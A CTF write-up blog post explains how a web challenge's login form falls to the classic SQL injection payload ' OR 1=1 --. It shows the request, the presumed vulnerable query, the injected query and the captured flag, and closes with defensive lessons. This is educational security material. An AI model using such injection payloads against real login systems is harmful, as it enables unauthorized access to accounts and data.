---
slug: ctf-writeup-web-challenge
title: "CTF Writeup: Exploiting SQL Injection in Web Challenge"
date: 2026-03-10
author: Farah Nurul
category: CTF Writeups
excerpt: Detailed writeup of a SQL injection challenge from the latest national CTF competition.
---

# CTF Writeup: SQL Injection Web Challenge

## Challenge Info
- **Name**: SecureLogin
- **Category**: Web
- **Points**: 300
- **Difficulty**: Medium

## Reconnaissance

The challenge presents a simple login form. Let's start by examining the request:

```http
POST /login HTTP/1.1
Content-Type: application/x-www-form-urlencoded

username=admin&password=test
```

## Exploitation

Testing for SQL injection with a classic payload:

```sql
' OR 1=1 --
```

The server returned a 200 response with the flag! The query was likely:

```sql
SELECT * FROM users WHERE username='$input' AND password='$pass'
```

Our injection transformed it to:

```sql
SELECT * FROM users WHERE username='' OR 1=1 --' AND password='test'
```

## Flag

```
FLAG{sql_1nj3ct10n_1s_st1ll_d4ng3r0us}
```

## Lessons Learned

1. Always use **parameterized queries**
2. Implement **input validation**
3. Use **WAF** (Web Application Firewall) as additional layer
